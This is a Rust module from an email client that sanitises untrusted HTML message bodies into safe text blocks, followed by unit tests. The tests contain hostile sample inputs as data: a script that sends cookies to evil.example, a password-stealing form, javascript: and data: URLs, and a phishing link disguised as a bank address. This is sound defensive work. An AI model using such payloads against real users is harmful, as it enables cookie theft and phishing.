//! Untrusted message bodies -> [`RenderedBody`].
//!
//! This is the only place HTML from the network is interpreted, and it is
//! interpreted as *data*: the document is parsed into a DOM and walked with
//! an allow-list that produces text runs with a handful of style flags.
//! There is no path from here to a network request, a script, CSS, or a
//! file: remote images become placeholders (and are counted), tracking
//! pixels and hidden pre-header text vanish, and links survive only with an
//! `http:`, `https:` or `mailto:` target, to be opened solely when the user
//! asks.

use romail_core::{BodyBlock, MessageBody, RenderedBody, TextSpan};
use scraper::{Html, Node};

type NodeRef<'a> = ego_tree::NodeRef<'a, Node>;

/// Bodies beyond this are truncated before parsing (protects the UI from
/// multi-megabyte HTML).
const MAX_INPUT_BYTES: usize = 2 * 1024 * 1024;
/// DOM depth beyond which a subtree is flattened to its text.
const MAX_DEPTH: usize = 150;
const MAX_URL_LEN: usize = 2048;
const MAX_QUOTE_DEPTH: u8 = 8;

/// The display form of a body: the plain-text part when there is one,
/// otherwise the sanitised conversion of the HTML part.
pub fn render_body(body: &MessageBody) -> RenderedBody {
    match (&body.plain, &body.html) {
        (Some(plain), _) if !plain.trim().is_empty() => plain_to_blocks(plain),
        (_, Some(html)) if !html.trim().is_empty() => html_to_blocks(html),
        _ => RenderedBody::default(),
    }
}

/// Validate a link target. Only absolute `http:`, `https:` and `mailto:`
/// URLs survive (protocol-relative ones are treated as https); the result
/// is the normalised URL, so what is shown is what would be opened.
pub fn sanitize_url(raw: &str) -> Option<String> {
    // Browsers ignore tabs and line breaks inside URLs ("java\nscript:").
    let cleaned: String = raw
        .trim()
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .collect();
    if cleaned.is_empty() || cleaned.len() > MAX_URL_LEN || cleaned.chars().any(char::is_control) {
        return None;
    }
    let candidate = if cleaned.starts_with("//") {
        format!("https:{cleaned}")
    } else {
        cleaned
    };
    let url = url::Url::parse(&candidate).ok()?;
    match url.scheme() {
        "http" | "https" => {
            url.host_str().filter(|h| !h.is_empty())?;
            Some(url.into())
        }
        "mailto" => Some(url.into()),
        _ => None,
    }
}

fn clip(input: &str) -> &str {
    if input.len() <= MAX_INPUT_BYTES {
        return input;
    }
    let mut end = MAX_INPUT_BYTES;
    while !input.is_char_boundary(end) {
        end -= 1;
    }
    &input[..end]
}

// ---------------------------------------------------------------------------
// Plain text
// ---------------------------------------------------------------------------

/// Leading `>` markers of a line: `(depth, rest)`.
fn quote_depth(line: &str) -> (u8, &str) {
    let mut depth = 0u8;
    let mut rest = line;
    loop {
        let trimmed = rest.strip_prefix(' ').unwrap_or(rest);
        match trimmed.strip_prefix('>') {
            Some(after) if depth < MAX_QUOTE_DEPTH => {
                depth += 1;
                rest = after;
            }
            _ => break,
        }
    }
    if depth > 0 {
        rest = rest.strip_prefix(' ').unwrap_or(rest);
        (depth, rest)
    } else {
        (0, line)
    }
}

fn looks_like_email(word: &str) -> bool {
    let mut parts = word.split('@');
    match (parts.next(), parts.next(), parts.next()) {
        (Some(local), Some(domain), None) => {
            !local.is_empty()
                && local
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || "._%+-".contains(c))
                && domain.contains('.')
                && !domain.starts_with('.')
                && !domain.ends_with('.')
                && domain
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-')
        }
        _ => false,
    }
}

/// Split text into spans, turning URLs and e-mail addresses into links.
fn linkify(text: &str) -> Vec<TextSpan> {
    let mut spans: Vec<TextSpan> = Vec::new();
    let mut plain = String::new();
    let mut rest = text;
    while !rest.is_empty() {
        let word_end = rest.find(char::is_whitespace).unwrap_or(rest.len());
        if word_end == 0 {
            let ws_end = rest
                .find(|c: char| !c.is_whitespace())
                .unwrap_or(rest.len());
            plain.push_str(&rest[..ws_end]);
            rest = &rest[ws_end..];
            continue;
        }
        let word = &rest[..word_end];
        rest = &rest[word_end..];
        // Peel wrapping punctuation: "(see https://x.y/z)." -> https://x.y/z
        let start = word
            .find(|c: char| !matches!(c, '(' | '<' | '[' | '"' | '\'' | '{'))
            .unwrap_or(word.len());
        let mut core = &word[start..];
        while let Some(last) = core.chars().next_back() {
            let strip = match last {
                '.' | ',' | ';' | ':' | '!' | '?' | '>' | ']' | '"' | '\'' | '}' => true,
                ')' => !core.contains('('),
                _ => false,
            };
            if !strip {
                break;
            }
            core = &core[..core.len() - last.len_utf8()];
        }
        let lower = core.to_ascii_lowercase();
        let target = if lower.starts_with("http://") || lower.starts_with("https://") {
            sanitize_url(core)
        } else if lower.starts_with("www.") && core.len() > 6 {
            sanitize_url(&format!("https://{core}"))
        } else if lower.starts_with("mailto:") {
            sanitize_url(core)
        } else if looks_like_email(core) {
            sanitize_url(&format!("mailto:{core}"))
        } else {
            None
        };
        match target {
            Some(link) => {
                plain.push_str(&word[..start]);
                if !plain.is_empty() {
                    spans.push(TextSpan::plain(std::mem::take(&mut plain)));
                }
                spans.push(TextSpan {
                    text: core.to_owned(),
                    link: Some(link),
                    ..Default::default()
                });
                plain.push_str(&word[start + core.len()..]);
            }
            None => plain.push_str(word),
        }
    }
    if !plain.is_empty() {
        spans.push(TextSpan::plain(plain));
    }
    spans
}

/// Plain text to blocks: paragraphs split at blank lines (line breaks inside
/// a paragraph are kept), `>`-quoted lines grouped into [`BodyBlock::Quote`]
/// by depth, URLs and addresses linkified.
pub fn plain_to_blocks(text: &str) -> RenderedBody {
    let text = clip(text).replace("\r\n", "\n").replace('\r', "\n");
    let mut blocks = Vec::new();
    let mut current: Vec<&str> = Vec::new();
    let mut current_depth = 0u8;
    let flush = |lines: &mut Vec<&str>, depth: u8, blocks: &mut Vec<BodyBlock>| {
        while lines.last().is_some_and(|l| l.trim().is_empty()) {
            lines.pop();
        }
        if lines.is_empty() {
            return;
        }
        let joined = lines.join("\n");
        lines.clear();
        let spans = linkify(&joined);
        blocks.push(if depth > 0 {
            BodyBlock::Quote { depth, spans }
        } else {
            BodyBlock::Paragraph { spans }
        });
    };
    for line in text.split('\n') {
        let (depth, rest) = quote_depth(line);
        let line = if depth > 0 { rest } else { line.trim_end() };
        if depth != current_depth {
            flush(&mut current, current_depth, &mut blocks);
            current_depth = depth;
        }
        if depth == 0 && line.trim().is_empty() {
            flush(&mut current, current_depth, &mut blocks);
            continue;
        }
        if current.is_empty() && line.trim().is_empty() {
            continue;
        }
        current.push(line);
    }
    flush(&mut current, current_depth, &mut blocks);
    RenderedBody {
        blocks,
        blocked_remote_images: 0,
    }
}

// ---------------------------------------------------------------------------
// HTML
// ---------------------------------------------------------------------------

#[derive(Clone, Default, PartialEq)]
struct Style {
    bold: bool,
    italic: bool,
    underline: bool,
    strikethrough: bool,
    code: bool,
    link: Option<String>,
}

#[derive(Clone, Copy, PartialEq)]
enum BlockKind {
    Paragraph,
    Heading(u8),
    ListItem { depth: u8, ordinal: Option<u32> },
}

struct ListState {
    ordered: bool,
    next: u32,
}

struct Builder {
    blocks: Vec<BodyBlock>,
    spans: Vec<TextSpan>,
    kind: BlockKind,
    quote_depth: u8,
    lists: Vec<ListState>,
    blocked_remote_images: u32,
}

fn is_invisible(c: char) -> bool {
    matches!(
        c,
        '\u{200B}'
            | '\u{200C}'
            | '\u{200D}'
            | '\u{2060}'
            | '\u{FEFF}'
            | '\u{00AD}'
            | '\u{034F}'
            | '\u{180E}'
    )
}

impl Builder {
    fn new() -> Self {
        Builder {
            blocks: Vec::new(),
            spans: Vec::new(),
            kind: BlockKind::Paragraph,
            quote_depth: 0,
            lists: Vec::new(),
            blocked_remote_images: 0,
        }
    }

    fn at_line_start(&self) -> bool {
        self.spans
            .last()
            .is_none_or(|s| s.text.ends_with('\n') || s.text.ends_with(' '))
    }

    fn push_text(&mut self, text: &str, style: &Style) {
        // Collapse whitespace the way HTML does; drop zero-width padding.
        let mut out = String::with_capacity(text.len());
        let mut pending_space = false;
        let mut at_start = self.at_line_start();
        for c in text.chars() {
            if is_invisible(c) || (c.is_control() && !c.is_whitespace()) {
                continue;
            }
            if c.is_whitespace() || c == '\u{00A0}' {
                pending_space = true;
                continue;
            }
            if pending_space && !at_start {
                out.push(' ');
            }
            pending_space = false;
            at_start = false;
            out.push(c);
        }
        if pending_space && !at_start {
            out.push(' ');
        }
        if out.is_empty() {
            return;
        }
        self.push_span(out, style);
    }

    fn push_span(&mut self, text: String, style: &Style) {
        if let Some(last) = self.spans.last_mut() {
            let same = last.bold == style.bold
                && last.italic == style.italic
                && last.underline == style.underline
                && last.strikethrough == style.strikethrough
                && last.code == style.code
                && last.link == style.link;
            if same {
                last.text.push_str(&text);
                return;
            }
        }
        self.spans.push(TextSpan {
            text,
            bold: style.bold,
            italic: style.italic,
            underline: style.underline,
            strikethrough: style.strikethrough,
            code: style.code,
            link: style.link.clone(),
        });
    }

    fn line_break(&mut self) {
        match self.spans.last_mut() {
            None => {}
            // Two breaks in a row end the paragraph.
            Some(last) if last.text.ends_with('\n') => self.flush(),
            Some(last) => {
                let trimmed = last.text.trim_end_matches(' ').len();
                last.text.truncate(trimmed);
                last.text.push('\n');
            }
        }
    }

    /// Ensure the next text is separated from the previous cell's text.
    fn cell_gap(&mut self) {
        if let Some(last) = self.spans.last_mut()
            && !last.text.ends_with([' ', '\n'])
        {
            last.text.push(' ');
        }
    }

    fn flush(&mut self) {
        let mut spans = std::mem::take(&mut self.spans);
        // Trim trailing whitespace of the block.
        while let Some(last) = spans.last_mut() {
            let trimmed = last.text.trim_end().len();
            last.text.truncate(trimmed);
            if last.text.is_empty() {
                spans.pop();
            } else {
                break;
            }
        }
        if let Some(first) = spans.first_mut() {
            let trimmed = first.text.trim_start().to_owned();
            first.text = trimmed;
        }
        spans.retain(|s| !s.text.is_empty());
        if spans.is_empty() {
            return;
        }
        let block = if self.quote_depth > 0 {
            BodyBlock::Quote {
                depth: self.quote_depth,
                spans,
            }
        } else {
            match self.kind {
                BlockKind::Paragraph => BodyBlock::Paragraph { spans },
                BlockKind::Heading(level) => BodyBlock::Heading { level, spans },
                BlockKind::ListItem { depth, ordinal } => {
                    // Later paragraphs of the same item are plain paragraphs.
                    self.kind = BlockKind::Paragraph;
                    BodyBlock::ListItem {
                        depth,
                        ordinal,
                        spans,
                    }
                }
            }
        };
        self.blocks.push(block);
    }

    fn finish(mut self) -> RenderedBody {
        self.flush();
        RenderedBody {
            blocks: self.blocks,
            blocked_remote_images: self.blocked_remote_images,
        }
    }
}

/// Elements whose entire subtree is discarded.
fn is_dropped(name: &str) -> bool {
    matches!(
        name,
        "script"
            | "style"
            | "head"
            | "title"
            | "meta"
            | "link"
            | "base"
            | "iframe"
            | "frame"
            | "frameset"
            | "object"
            | "embed"
            | "applet"
            | "form"
            | "input"
            | "button"
            | "select"
            | "textarea"
            | "svg"
            | "math"
            | "noscript"
            | "template"
            | "canvas"
            | "audio"
            | "video"
            | "source"
            | "track"
            | "map"
            | "area"
            | "dialog"
    )
}

fn is_block(name: &str) -> bool {
    matches!(
        name,
        "p" | "div"
            | "section"
            | "article"
            | "header"
            | "footer"
            | "main"
            | "aside"
            | "nav"
            | "table"
            | "tbody"
            | "thead"
            | "tfoot"
            | "tr"
            | "caption"
            | "ul"
            | "ol"
            | "dl"
            | "dt"
            | "dd"
            | "figure"
            | "figcaption"
            | "address"
            | "center"
            | "fieldset"
            | "details"
            | "summary"
            | "body"
            | "html"
            | "h1"
            | "h2"
            | "h3"
            | "h4"
            | "h5"
            | "h6"
            | "blockquote"
            | "li"
            | "pre"
            | "hr"
    )
}

/// CSS is never applied, but content the sender explicitly hides (pre-header
/// padding, "view in browser" tricks) is not shown either.
fn is_hidden(element: &scraper::node::Element) -> bool {
    if element.attr("hidden").is_some() {
        return true;
    }
    let Some(style) = element.attr("style") else {
        return false;
    };
    let compact: String = style
        .chars()
        .filter(|c| !c.is_whitespace())
        .collect::<String>()
        .to_ascii_lowercase();
    compact.contains("display:none")
        || compact.contains("visibility:hidden")
        || compact.contains("mso-hide:all")
        || compact.contains("font-size:0px")
        || compact.contains("font-size:0;")
        || compact.ends_with("font-size:0")
        || compact.contains("max-height:0px")
        || compact.contains("max-height:0;")
        || compact.contains("opacity:0;")
        || compact.ends_with("opacity:0")
}

fn dimension(element: &scraper::node::Element, name: &str) -> Option<u32> {
    element
        .attr(name)?
        .trim()
        .trim_end_matches("px")
        .parse::<f32>()
        .ok()
        .map(|v| v.max(0.0) as u32)
}

fn looks_like_url(text: &str) -> Option<String> {
    let t = text.trim();
    if t.is_empty() || t.contains(char::is_whitespace) {
        return None;
    }
    let lower = t.to_ascii_lowercase();
    let candidate = if lower.starts_with("http://") || lower.starts_with("https://") {
        t.to_owned()
    } else if lower.starts_with("www.") {
        format!("https://{t}")
    } else {
        let host = lower.split('/').next().unwrap_or("");
        let tld_ok = host
            .rsplit('.')
            .next()
            .is_some_and(|tld| tld.len() >= 2 && tld.chars().all(|c| c.is_ascii_alphabetic()));
        if host.contains('.') && !host.contains('@') && tld_ok {
            format!("https://{t}")
        } else {
            return None;
        }
    };
    let url = url::Url::parse(&candidate).ok()?;
    url.host_str()
        .map(|h| h.trim_start_matches("www.").to_ascii_lowercase())
}

fn link_host(link: &str) -> Option<String> {
    url::Url::parse(link)
        .ok()?
        .host_str()
        .map(|h| h.trim_start_matches("www.").to_ascii_lowercase())
}

fn collect_text(node: NodeRef<'_>, out: &mut String) {
    // Iterative: safe for arbitrarily deep trees.
    for descendant in node.descendants() {
        if let Node::Text(text) = descendant.value() {
            out.push_str(text);
        }
    }
}

fn walk(node: NodeRef<'_>, style: &Style, depth: usize, b: &mut Builder) {
    match node.value() {
        Node::Text(text) => b.push_text(text, style),
        Node::Element(element) => {
            let name = element.name().to_ascii_lowercase();
            let name = name.as_str();
            if is_dropped(name) || is_hidden(element) {
                return;
            }
            if depth > MAX_DEPTH {
                let mut text = String::new();
                collect_text(node, &mut text);
                b.push_text(&text, style);
                return;
            }
            match name {
                "br" => {
                    b.line_break();
                    return;
                }
                "hr" => {
                    b.flush();
                    b.blocks.push(BodyBlock::Rule);
                    return;
                }
                "img" => {
                    let width = dimension(element, "width");
                    let height = dimension(element, "height");
                    let src = element
                        .attr("src")
                        .unwrap_or("")
                        .trim()
                        .to_ascii_lowercase();
                    let remote = src.starts_with("http://")
                        || src.starts_with("https://")
                        || src.starts_with("//");
                    if remote {
                        b.blocked_remote_images += 1;
                    }
                    let pixel = matches!(width, Some(0 | 1)) || matches!(height, Some(0 | 1));
                    if pixel {
                        return; // tracking pixel / spacer: vanishes
                    }
                    let mut alt = String::new();
                    for c in element.attr("alt").unwrap_or("").chars() {
                        if !c.is_control() && !is_invisible(c) {
                            alt.push(c);
                        }
                    }
                    let alt = alt.split_whitespace().collect::<Vec<_>>().join(" ");
                    // Undescribed remote images are layout decoration.
                    if alt.is_empty() && remote {
                        return;
                    }
                    b.flush();
                    b.blocks.push(BodyBlock::ImagePlaceholder { alt });
                    return;
                }
                "pre" => {
                    b.flush();
                    let mut text = String::new();
                    collect_text(node, &mut text);
                    let text: String = text
                        .replace("\r\n", "\n")
                        .chars()
                        .filter(|c| !c.is_control() || *c == '\n' || *c == '\t')
                        .collect();
                    let text = text.trim_matches('\n').to_owned();
                    if !text.trim().is_empty() {
                        if b.quote_depth > 0 {
                            b.blocks.push(BodyBlock::Quote {
                                depth: b.quote_depth,
                                spans: vec![TextSpan {
                                    text,
                                    code: true,
                                    ..Default::default()
                                }],
                            });
                        } else {
                            b.blocks.push(BodyBlock::Preformatted { text });
                        }
                    }
                    return;
                }
                _ => {}
            }

            let block = is_block(name);
            if block {
                b.flush();
            }
            let mut child_style = style.clone();
            let saved_kind = b.kind;
            let saved_quote = b.quote_depth;
            let mut mismatch_note: Option<String> = None;
            match name {
                "b" | "strong" => child_style.bold = true,
                "i" | "em" | "cite" | "var" | "dfn" => child_style.italic = true,
                "u" | "ins" => child_style.underline = true,
                "s" | "strike" | "del" => child_style.strikethrough = true,
                "code" | "kbd" | "samp" | "tt" => child_style.code = true,
                "a" => {
                    child_style.link = element.attr("href").and_then(sanitize_url);
                    if let Some(link) = &child_style.link {
                        let mut text = String::new();
                        collect_text(node, &mut text);
                        if let (Some(shown), Some(actual)) =
                            (looks_like_url(&text), link_host(link))
                            && shown != actual
                        {
                            mismatch_note = Some(format!(" [{link}]"));
                        }
                    }
                }
                "h1" => b.kind = BlockKind::Heading(1),
                "h2" => b.kind = BlockKind::Heading(2),
                "h3" => b.kind = BlockKind::Heading(3),
                "h4" => b.kind = BlockKind::Heading(4),
                "h5" => b.kind = BlockKind::Heading(5),
                "h6" => b.kind = BlockKind::Heading(6),
                "blockquote" => b.quote_depth = (b.quote_depth + 1).min(MAX_QUOTE_DEPTH),
                "ul" | "ol" => {
                    let start = element
                        .attr("start")
                        .and_then(|s| s.trim().parse::<u32>().ok())
                        .unwrap_or(1);
                    b.lists.push(ListState {
                        ordered: name == "ol",
                        next: start,
                    });
                }
                "li" => {
                    let depth = b.lists.len().clamp(1, 16) as u8;
                    let ordinal = b.lists.last_mut().and_then(|list| {
                        list.ordered.then(|| {
                            let n = list.next;
                            list.next = list.next.saturating_add(1);
                            n
                        })
                    });
                    b.kind = BlockKind::ListItem { depth, ordinal };
                }
                "td" | "th" => b.cell_gap(),
                _ => {}
            }
            for child in node.children() {
                walk(child, &child_style, depth + 1, b);
            }
            if let Some(note) = mismatch_note {
                b.push_span(note, style);
            }
            if block {
                b.flush();
            }
            match name {
                "ul" | "ol" => {
                    b.lists.pop();
                }
                "td" | "th" => b.cell_gap(),
                _ => {}
            }
            b.kind = saved_kind;
            b.quote_depth = saved_quote;
        }
        Node::Document | Node::Fragment => {
            for child in node.children() {
                walk(child, style, depth + 1, b);
            }
        }
        // Comments (including conditional comments), doctype, PIs: dropped.
        _ => {}
    }
}

/// Sanitise an HTML body into display blocks. See the module docs for what
/// is dropped; nothing in the input can cause I/O.
pub fn html_to_blocks(html: &str) -> RenderedBody {
    let document = Html::parse_document(clip(html));
    let mut builder = Builder::new();
    walk(document.tree.root(), &Style::default(), 0, &mut builder);
    builder.finish()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn para(text: &str) -> BodyBlock {
        BodyBlock::Paragraph {
            spans: vec![TextSpan::plain(text)],
        }
    }

    fn all_links(body: &RenderedBody) -> Vec<String> {
        let mut out = Vec::new();
        for block in &body.blocks {
            let spans = match block {
                BodyBlock::Paragraph { spans }
                | BodyBlock::Heading { spans, .. }
                | BodyBlock::Quote { spans, .. }
                | BodyBlock::ListItem { spans, .. } => spans,
                _ => continue,
            };
            out.extend(spans.iter().filter_map(|s| s.link.clone()));
        }
        out
    }

    #[test]
    fn url_sanitiser_allows_only_web_and_mail_links() {
        assert_eq!(
            sanitize_url(" https://example.com/a?b=c#d ").as_deref(),
            Some("https://example.com/a?b=c#d")
        );
        assert_eq!(
            sanitize_url("HTTP://Example.COM").as_deref(),
            Some("http://example.com/")
        );
        assert_eq!(
            sanitize_url("mailto:ada@example.com?subject=Hi").as_deref(),
            Some("mailto:ada@example.com?subject=Hi")
        );
        assert_eq!(
            sanitize_url("//cdn.example.com/x").as_deref(),
            Some("https://cdn.example.com/x")
        );
        for bad in [
            "javascript:alert(1)",
            "JaVaScRiPt:alert(1)",
            "java\nscript:alert(1)",
            " \tjavascript:alert(1)",
            "data:text/html,<script>alert(1)</script>",
            "file:///etc/passwd",
            "vbscript:msgbox(1)",
            "ftp://example.com/x",
            "x-apple-data-detectors://0",
            "/relative/path",
            "#fragment",
            "",
            "https://",
        ] {
            assert_eq!(sanitize_url(bad), None, "{bad:?}");
        }
        assert_eq!(
            sanitize_url(&format!("https://e.com/{}", "a".repeat(3000))),
            None
        );
        // IDN hosts are shown in their real (punycode) form.
        assert_eq!(
            sanitize_url("https://аpple.com/").as_deref(),
            Some("https://xn--pple-43d.com/")
        );
    }

    #[test]
    fn plain_text_paragraphs_quotes_and_links() {
        let body = plain_to_blocks(
            "Hi Bob,\r\nsee https://example.com/a(b). Thanks!\r\n\r\n\r\nOn Monday Ada wrote:\n> first line\n> second (ada@example.com)\n>> deeper\n> back\n\n-- \nAda\nwww.example.org",
        );
        assert_eq!(body.blocked_remote_images, 0);
        assert_eq!(body.blocks.len(), 6, "{:#?}", body.blocks);
        assert_eq!(
            body.blocks[0],
            BodyBlock::Paragraph {
                spans: vec![
                    TextSpan::plain("Hi Bob,\nsee "),
                    TextSpan {
                        text: "https://example.com/a(b)".into(),
                        link: Some("https://example.com/a(b)".into()),
                        ..Default::default()
                    },
                    TextSpan::plain(". Thanks!"),
                ]
            }
        );
        assert_eq!(body.blocks[1], para("On Monday Ada wrote:"));
        match &body.blocks[2] {
            BodyBlock::Quote { depth: 1, spans } => {
                assert_eq!(spans[0].text, "first line\nsecond (");
                assert_eq!(spans[1].link.as_deref(), Some("mailto:ada@example.com"));
            }
            other => panic!("{other:?}"),
        }
        assert_eq!(
            body.blocks[3],
            BodyBlock::Quote {
                depth: 2,
                spans: vec![TextSpan::plain("deeper")]
            }
        );
        assert_eq!(
            body.blocks[4],
            BodyBlock::Quote {
                depth: 1,
                spans: vec![TextSpan::plain("back")]
            }
        );
        assert_eq!(
            all_links(&body).last().map(String::as_str),
            Some("https://www.example.org/")
        );
        assert_eq!(plain_to_blocks("   \n\n ").blocks, vec![]);
    }

    #[test]
    fn plain_text_never_produces_unsafe_links() {
        let body = plain_to_blocks(
            "click javascript:alert(1) or data:text/html,x or file:///etc/passwd or mailto:a@b.co",
        );
        assert_eq!(all_links(&body), vec!["mailto:a@b.co".to_string()]);
    }

    #[test]
    fn html_structure_is_reduced_to_styled_blocks() {
        let body = html_to_blocks(
            r#"<html><head><title>T</title><style>p{color:red}</style></head><body>
            <h1>Weekly  <em>update</em></h1>
            <p>Hello <b>Bob</b>,<br>second&nbsp;line <a href="https://example.com/x">the docs</a>.</p>
            <ul><li>one</li><li>two <code>x = 1</code><ul><li>nested</li></ul></li></ul>
            <ol start="3"><li>three</li><li><s>four</s></li></ol>
            <hr>
            <pre>fn main() {
    println!("hi");
}</pre>
            <blockquote><p>quoted <u>text</u></p><blockquote>deeper</blockquote></blockquote>
            <table><tr><td>Total</td><td>$12.00</td></tr><tr><td>Tax</td><td>$1.00</td></tr></table>
            </body></html>"#,
        );
        let b = &body.blocks;
        assert_eq!(
            b[0],
            BodyBlock::Heading {
                level: 1,
                spans: vec![
                    TextSpan::plain("Weekly "),
                    TextSpan {
                        text: "update".into(),
                        italic: true,
                        ..Default::default()
                    }
                ]
            }
        );
        assert_eq!(
            b[1],
            BodyBlock::Paragraph {
                spans: vec![
                    TextSpan::plain("Hello "),
                    TextSpan {
                        text: "Bob".into(),
                        bold: true,
                        ..Default::default()
                    },
                    TextSpan::plain(",\nsecond line "),
                    TextSpan {
                        text: "the docs".into(),
                        link: Some("https://example.com/x".into()),
                        ..Default::default()
                    },
                    TextSpan::plain("."),
                ]
            }
        );
        assert_eq!(
            b[2],
            BodyBlock::ListItem {
                depth: 1,
                ordinal: None,
                spans: vec![TextSpan::plain("one")]
            }
        );
        assert_eq!(
            b[3],
            BodyBlock::ListItem {
                depth: 1,
                ordinal: None,
                spans: vec![
                    TextSpan::plain("two "),
                    TextSpan {
                        text: "x = 1".into(),
                        code: true,
                        ..Default::default()
                    }
                ]
            }
        );
        assert_eq!(
            b[4],
            BodyBlock::ListItem {
                depth: 2,
                ordinal: None,
                spans: vec![TextSpan::plain("nested")]
            }
        );
        assert_eq!(
            b[5],
            BodyBlock::ListItem {
                depth: 1,
                ordinal: Some(3),
                spans: vec![TextSpan::plain("three")]
            }
        );
        assert_eq!(
            b[6],
            BodyBlock::ListItem {
                depth: 1,
                ordinal: Some(4),
                spans: vec![TextSpan {
                    text: "four".into(),
                    strikethrough: true,
                    ..Default::default()
                }]
            }
        );
        assert_eq!(b[7], BodyBlock::Rule);
        assert_eq!(
            b[8],
            BodyBlock::Preformatted {
                text: "fn main() {\n    println!(\"hi\");\n}".into()
            }
        );
        assert_eq!(
            b[9],
            BodyBlock::Quote {
                depth: 1,
                spans: vec![
                    TextSpan::plain("quoted "),
                    TextSpan {
                        text: "text".into(),
                        underline: true,
                        ..Default::default()
                    }
                ]
            }
        );
        assert_eq!(
            b[10],
            BodyBlock::Quote {
                depth: 2,
                spans: vec![TextSpan::plain("deeper")]
            }
        );
        assert_eq!(b[11], para("Total $12.00"));
        assert_eq!(b[12], para("Tax $1.00"));
        assert_eq!(b.len(), 13);
        assert_eq!(body.blocked_remote_images, 0);
    }

    #[test]
    fn active_and_hidden_content_is_dropped() {
        let body = html_to_blocks(
            r#"<p>Visible</p>
            <script>document.location='https://evil.example/'+document.cookie</script>
            <style>@import url(https://evil.example/x.css);</style>
            <iframe src="https://evil.example/frame">frame text</iframe>
            <object data="https://evil.example/o.swf">object text</object>
            <embed src="https://evil.example/e">
            <form action="https://evil.example/steal"><input name="pw" value="x">Enter password<button>Go</button></form>
            <svg><script>alert(1)</script><text>svg text</text></svg>
            <noscript>noscript text</noscript>
            <div style="display:none">preheader padding</div>
            <span style="font-size: 0px">zero size</span>
            <div hidden>hidden attr</div>
            <!-- comment text --><!--[if mso]>mso text<![endif]-->
            <p onclick="alert(1)" style="background:url(https://evil.example/bg.png)">After</p>
            <a href="javascript:alert(1)">js link</a>
            <a href="data:text/html;base64,PHNjcmlwdD4=">data link</a>
            <a href="vbscript:x">vb</a> <a href="  JAVA&#x09;SCRIPT:alert(1)">tab</a>"#,
        );
        let text = body.to_plain_text();
        assert!(text.contains("Visible") && text.contains("After"), "{text}");
        for gone in [
            "evil",
            "cookie",
            "import",
            "frame text",
            "object text",
            "password",
            "Go",
            "svg text",
            "noscript",
            "preheader",
            "zero size",
            "hidden attr",
            "comment",
            "mso",
            "alert",
        ] {
            assert!(!text.contains(gone), "{gone:?} leaked into {text:?}");
        }
        // The link texts stay readable but none of them is a link.
        assert!(text.contains("js link") && text.contains("data link"));
        assert_eq!(all_links(&body), Vec::<String>::new());
        let serialized = serde_json::to_string(&body).unwrap();
        assert!(!serialized.contains("javascript") && !serialized.contains("evil.example"));
        assert_eq!(body.blocked_remote_images, 0);
    }

    #[test]
    fn remote_images_are_never_loaded_only_counted() {
        let body = html_to_blocks(
            r#"<p>Hi</p>
            <img src="https://tracker.example/open.gif?id=42" width="1" height="1">
            <img src="http://cdn.example/banner.png" alt="Spring   sale">
            <img src="//cdn.example/spacer.gif">
            <img src="cid:logo123" alt="Company logo">
            <img src="data:image/png;base64,AAAA">
            <p>Bye</p>"#,
        );
        assert_eq!(body.blocked_remote_images, 3);
        assert_eq!(
            body.blocks,
            vec![
                para("Hi"),
                BodyBlock::ImagePlaceholder {
                    alt: "Spring sale".into()
                },
                BodyBlock::ImagePlaceholder {
                    alt: "Company logo".into()
                },
                BodyBlock::ImagePlaceholder { alt: String::new() },
                para("Bye"),
            ]
        );
        assert!(
            !serde_json::to_string(&body)
                .unwrap()
                .contains("tracker.example")
        );
    }

    #[test]
    fn deceptive_links_show_their_real_target() {
        let body = html_to_blocks(
            r#"<p><a href="https://evil.example/login">https://www.mybank.com/login</a> and
               <a href="https://www.example.com/a">example.com</a> and
               <a href="https://ok.example/">Click here</a></p>"#,
        );
        let text = body.to_plain_text();
        assert!(
            text.contains("https://www.mybank.com/login [https://evil.example/login]"),
            "{text}"
        );
        // Same host (ignoring www.) and non-URL text get no annotation.
        assert!(text.contains("example.com and Click here"), "{text}");
        assert_eq!(all_links(&body).len(), 3);
    }

    #[test]
    fn pathological_documents_do_not_blow_up() {
        let deep = format!("{}deep text{}", "<div>".repeat(5000), "</div>".repeat(5000));
        let body = html_to_blocks(&deep);
        assert_eq!(body.to_plain_text().trim(), "deep text");

        let huge = format!("<p>start</p>{}", "<p>x</p>".repeat(400_000));
        assert!(huge.len() > MAX_INPUT_BYTES);
        let body = html_to_blocks(&huge);
        assert!(body.blocks.len() < 300_000);
        assert_eq!(body.blocks[0], para("start"));

        assert_eq!(html_to_blocks("").blocks, vec![]);
        assert_eq!(html_to_blocks("<<<>>><p").blocks.len(), 1);
        let unclosed = html_to_blocks("<b>bold <i>both <p>para</b> tail");
        assert!(unclosed.to_plain_text().contains("para"));
    }

    #[test]
    fn render_body_prefers_plain_and_falls_back_to_html() {
        let both = MessageBody {
            plain: Some("plain version".into()),
            html: Some("<p>html version</p>".into()),
        };
        assert_eq!(render_body(&both).blocks, vec![para("plain version")]);
        let html_only = MessageBody {
            plain: Some("  \n".into()),
            html: Some("<p>html <b>version</b></p>".into()),
        };
        assert_eq!(render_body(&html_only).to_plain_text(), "html version\n");
        assert_eq!(
            render_body(&MessageBody::default()),
            RenderedBody::default()
        );
    }

    #[test]
    fn zero_width_padding_and_whitespace_are_normalised() {
        let body = html_to_blocks(
            "<p>  a\u{200B}b \n\t c&nbsp;&nbsp;d\u{FEFF}  </p><p>\u{200C}&nbsp;</p>",
        );
        assert_eq!(body.blocks, vec![para("ab c d")]);
    }
}
